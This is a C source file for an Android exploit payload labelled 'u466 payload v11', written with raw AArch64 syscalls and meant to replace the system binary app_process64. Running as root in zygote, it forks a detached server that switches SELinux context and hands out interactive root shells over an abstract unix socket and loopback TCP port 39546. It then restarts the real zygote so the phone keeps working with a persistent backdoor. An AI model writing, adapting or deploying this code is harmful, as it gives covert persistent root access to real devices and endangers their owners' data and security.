/*
 * u466 payload v11 — hybrid flow (PuraRoot app + one adb command).
 *
 * uid != 0 (shell execs of the patched app_process64: am/pm wrappers)
 *     -> passthrough to the real binary (linker64 /data/local/tmp/.a64,
 *        or .origsh/.orig fallbacks).
 * uid == 0 && zygote domain (zygote restart after the crasher fires)
 *     -> 1. fork the root server child: setsid() + setcon(untrusted_app)
 *           + serve abstract \0u466 forever. Independent of the parent,
 *           so it SURVIVES the recovery exit => persistent root on a
 *           working phone.
 *     -> 2. parent polls /data/local/tmp/u466.exit (shell creates it
 *           after restoring app_process64) and exits on sight =>
 *           init restarts the REAL zygote => homescreen.
 *
 * No libc: raw AArch64 syscalls only.
 */
typedef unsigned long ul;



static long sc(ul n, ul a, ul b, ul c, ul d, ul e, ul f)
{
	register ul x0 __asm__("x0") = a;
	register ul x1 __asm__("x1") = b;
	register ul x2 __asm__("x2") = c;
	register ul x3 __asm__("x3") = d;
	register ul x4 __asm__("x4") = e;
	register ul x5 __asm__("x5") = f;
	register ul x8 __asm__("x8") = n;

	__asm__ volatile("svc 0"
			 : "+r"(x0)
			 : "r"(x8), "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x5)
			 : "memory");
	return (long)x0;
}

static long slen(const char *s)
{
	long n = 0;

	while (s[n])
		n++;
	return n;
}

static void wstr(int fd, const char *s)
{
	if (fd >= 0)
		(void)sc(64, (ul)fd, (ul)s, (ul)slen(s), 0, 0, 0);
}

#define AT_FDCWD ((ul)-100)
#define O_WRCREATE2 (1 | 64 | 1024)	/* O_WRONLY|O_CREAT|O_APPEND */

static char **g_envp;


/* switch this process to an app domain that CAN exec /system/bin/sh.
 * zygote has `allow zygote appdomain:process dyntransition`. */
static void setcon_untrusted(void)
{
	int fd = (int)sc(56, AT_FDCWD, (ul)"/proc/self/attr/current", 1, 0,
			  0, 0);	/* O_WRONLY */

	if (fd >= 0) {
		(void)sc(64, (ul)fd, (ul)"u:r:untrusted_app:s0", 20, 0, 0,
			 0);
		(void)sc(57, (ul)fd, 0, 0, 0, 0, 0);
	}
}

/*
 * uid2000 handoff (am/pm/uiautomator execs of the patched
 * app_process64 while the window is open): the real binary lives at
 * /data/local/tmp/.a64 (shell_data_file, shell CAN exec it) and runs
 * through linker64 ([unrestricted] namespace, NO LD_LIBRARY_PATH).
 */
static void handoff(char **argv, char **envp)
{
	char *na[20];
	int i, j = 0;

	na[j++] = (char *)"linker64";
	na[j++] = (char *)"/data/local/tmp/.a64";
	for (i = 1; argv[i] && j < 18; i++)
		na[j++] = argv[i];
	na[j] = 0;
	sc(221, (ul)"/system/bin/linker64", (ul)na, (ul)envp, 0, 0, 0);

	/* fallbacks */
	{
		const char *ot = "/data/local/tmp/.orig";
		char *a0 = argv[0] ? argv[0] : (char *)"";
		long l = 0;

		while (a0[l])
			l++;
		if (l >= 2 && a0[l - 1] == 'h' && a0[l - 2] == 's' &&
		    (l == 2 || a0[l - 3] == '/'))
			ot = "/data/local/tmp/.origsh";
		sc(221, (ul)ot, (ul)argv, (ul)envp, 0, 0, 0);
	}
	sc(93, 127, 0, 0, 0, 0, 0);
}

static int in_zygote(void)
{
	char b[64];
	int fd = (int)sc(56, AT_FDCWD, (ul)"/proc/self/attr/current", 0, 0,
			 0, 0);
	long n, i;

	if (fd < 0)
		return 0;
	n = sc(63, (ul)fd, (ul)b, 63, 0, 0, 0);
	(void)sc(57, (ul)fd, 0, 0, 0, 0, 0);
	if (n <= 0)
		return 0;
	for (i = 0; i + 6 <= n; i++)
		if (b[i] == 'z' && b[i + 1] == 'y' && b[i + 2] == 'g' &&
		    b[i + 3] == 'o' && b[i + 4] == 't' && b[i + 5] == 'e')
			return 1;
	return 0;
}

static void hang(void)
{
	for (;;) {
		long ts[2];

		ts[0] = 0x7fffffff;
		ts[1] = 0;
		(void)sc(101, (ul)ts, 0, 0, 0, 0, 0);	/* nanosleep */
	}
}

/*
 * Root shell server on abstract \0u466 (v8-proven body). Runs in the
 * forked child AFTER setsid(): survives the parent's recovery exit.
 * setcon here + retried per-connection (v8 lesson): the one domain
 * that can exec /system/bin/sh.
 */
static void server_loop(void)
{
	long s, t, c, p;
	char sa[7];
	struct {
		int fd;
		short ev;
		short rev;
	} fds[2];

	setcon_untrusted();
	s = sc(198, 1, 1, 0, 0, 0, 0);	/* AF_UNIX, SOCK_STREAM */
	sa[0] = 1;
	sa[1] = 0;
	sa[2] = 0;			/* abstract */
	sa[3] = 'u';
	sa[4] = '4';
	sa[5] = '6';
	sa[6] = '6';
	if (s >= 0 && sc(200, (ul)s, (ul)sa, 7, 0, 0, 0) != 0)
		s = -1;
	if (s >= 0 && sc(201, (ul)s, 1, 0, 0, 0, 0) != 0)
		s = -1;

	/* v13: ALSO listen on TCP 127.0.0.1:39546. The app cannot use
	 * the abstract unix socket (Huawei kernel denies untrusted_app
	 * -> untrusted_app connectto at runtime despite policy), but
	 * TCP loopback is fully allowed (name_bind + self tcp perms). */
	t = sc(198, 2, 1, 0, 0, 0, 0);	/* AF_INET, SOCK_STREAM */
	if (t >= 0) {
		char b[16];
		long i;

		for (i = 0; i < 16; i++)
			b[i] = 0;
		b[0] = 2;		/* AF_INET */
		b[2] = (char)0x9a;	/* port 39546 (network order) */
		b[3] = (char)0x7a;
		b[4] = 127;
		b[7] = 1;		/* 127.0.0.1 */
		if (sc(200, (ul)t, (ul)b, 16, 0, 0, 0) != 0 ||
		    sc(201, (ul)t, 8, 0, 0, 0, 0) != 0) {
			(void)sc(57, (ul)t, 0, 0, 0, 0, 0);
			t = -1;
		}
	}

	if (s < 0 && t < 0)
		sc(93, 1, 0, 0, 0, 0, 0);

	for (;;) {
		fds[0].fd = (int)s;
		fds[0].ev = 1;		/* POLLIN */
		fds[0].rev = 0;
		fds[1].fd = (int)t;
		fds[1].ev = 1;
		fds[1].rev = 0;
		if (sc(73, (ul)fds, (t < 0) ? 1 : 2, 0, 0, 0, 0) < 0)
			continue;
		c = -1;
		if (s >= 0 && fds[0].rev)
			c = sc(202, (ul)s, 0, 0, 0, 0, 0);
		else if (t >= 0 && fds[1].rev)
			c = sc(202, (ul)t, 0, 0, 0, 0, 0);
		if (c >= 0) {
			p = sc(220, 17, 0, 0, 0, 0, 0);
			if (p == 0) {
				char *sh[3];
				char **ev = g_envp;

				setcon_untrusted();	/* retry: may have
							 * failed in parent */
				sh[0] = (char *)"/system/bin/sh";
				sh[1] = (char *)"-i";
				sh[2] = 0;
				/* dup3(c,0/1/2,0) */
				(void)sc(24, (ul)c, 0, 0, 0, 0, 0);
				(void)sc(24, (ul)c, 1, 0, 0, 0, 0);
				(void)sc(24, (ul)c, 2, 0, 0, 0, 0);
				if (c > 2)
					(void)sc(57, (ul)c, 0, 0, 0, 0, 0);
				sc(221, (ul)"/system/bin/sh", (ul)sh, (ul)ev,
				   0, 0, 0);
				(void)sc(64, (ul)c, (ul)"X", 1, 0, 0, 0);
				sc(93, 127, 0, 0, 0, 0, 0);
			}
			(void)sc(57, (ul)c, 0, 0, 0, 0, 0);
		}
	}
}

/*
 * The C prologue would adjust sp BEFORE any inline asm could read the
 * kernel's entry stack (argc/argv live there) — so _start is pure
 * file-scope assembly.
 */
__asm__(
	".global _start\n"
	".type _start, %function\n"
	"_start:\n"
	"	mov x0, sp\n"
	"	b pw_main\n"
);

void pw_main(unsigned long entry_sp)
{
	ul argv_ul, envp_ul;
	long argc, uid;
	char **argv, **envp;

	argc = *(long *)entry_sp;
	argv = (char **)(entry_sp + 8);
	envp = argv + argc + 1;
	argv_ul = (ul)argv;
	envp_ul = (ul)envp;
	g_envp = envp;

	(void)sc(146, 0, 0, 0, 0, 0, 0);	/* setuid(0) */
	(void)sc(144, 0, 0, 0, 0, 0, 0);	/* setgid(0) */

	uid = sc(174, 0, 0, 0, 0, 0, 0);
	if (uid == 0) {
		/* v11: zygote-restart path. Fork the independent root
		 * server (setsid -> survives us), then poll for the
		 * shell-created exit file. go.sh restores app_process64
		 * BEFORE creating it, so our exit makes init restart the
		 * REAL zygote => homescreen; the server child keeps
		 * serving => persistent root on a working phone. */
		long r;

		if (!in_zygote())
			sc(93, 0, 0, 0, 0, 0, 0);	/* not zygote: done */
		r = sc(220, 17, 0, 0, 0, 0, 0);	/* fork */
		if (r == 0) {
			(void)sc(157, 0, 0, 0, 0, 0, 0);	/* setsid */
			server_loop();		/* never returns */
		}
		if (r < 0)
			hang();
		for (;;) {
			int fd = (int)sc(56, AT_FDCWD,
					  (ul)"/system/bin/app_process64",
					  0, 0, 0, 0);

			/* Poll OUR OWN executable: zygote reading its exe
			 * is always allowed (no file-permission gamble).
			 * While patched e_type == ET_EXEC (2); go.sh's
			 * restore puts the original ET_DYN (3) back -> exit
			 * -> init restarts the REAL zygote -> homescreen. */
			if (fd >= 0) {
				unsigned char t[2];

				/* restored (ET_DYN)? -> exec the REAL zygote
				 * in this very process: init never sees a
				 * service stop, so it kills NOTHING — the
				 * server child survives untouched. */
				if (sc(67, (ul)fd, (ul)t, 2, 16, 0, 0) == 2 &&
				    t[0] != 2) {
					(void)sc(57, (ul)fd, 0, 0, 0, 0, 0);
					sc(221, (ul)"/system/bin/app_process64",
					   argv_ul, envp_ul, 0, 0, 0);
					/* exec failed: keep polling */
				} else {
					(void)sc(57, (ul)fd, 0, 0, 0, 0, 0);
				}
			}
			{
				long ts[2];

				ts[0] = 1;
				ts[1] = 0;
				(void)sc(101, (ul)ts, 0, 0, 0, 0, 0);
			}
		}
	}

	/*
	 * Passthrough (uid2000 execs of the patched app_process64):
	 *  - argv0 contains "app_process" -> real binary at
	 *    /data/local/tmp/.a64 via linker64
	 *  - argv0 is "sh"/".../sh" -> saved mksh (.origsh)
	 *  - anything else -> saved toybox/app64 (.orig)
	 */
	{
		char *a0 = argv[0] ? argv[0] : (char *)"";
		long l = 0, i;

		while (a0[l])
			l++;
		for (i = 0; i + 11 <= l; i++) {
			if (a0[i] == 'a' && a0[i + 1] == 'p' &&
			    a0[i + 2] == 'p' && a0[i + 3] == '_' &&
			    a0[i + 4] == 'p' && a0[i + 5] == 'r' &&
			    a0[i + 6] == 'o' && a0[i + 7] == 'c' &&
			    a0[i + 8] == 'e' && a0[i + 9] == 's' &&
			    a0[i + 10] == 's')
				handoff(argv, envp);	/* no return */
		}
		if (l >= 2 && a0[l - 1] == 'h' && a0[l - 2] == 's' &&
		    (l == 2 || a0[l - 3] == '/'))
			sc(221, (ul)"/data/local/tmp/.origsh", argv_ul,
			   envp_ul, 0, 0, 0);
		else
			sc(221, (ul)"/data/local/tmp/.orig", argv_ul,
			   envp_ul, 0, 0, 0);
	}

	/* only reached if the fallbacks are missing/unexecutable */
	(void)sc(56, AT_FDCWD, (ul)"/data/local/tmp/.u466_attempted",
		 O_WRCREATE2, 0666, 0, 0);
	sc(93, 127, 0, 0, 0, 0, 0);
}
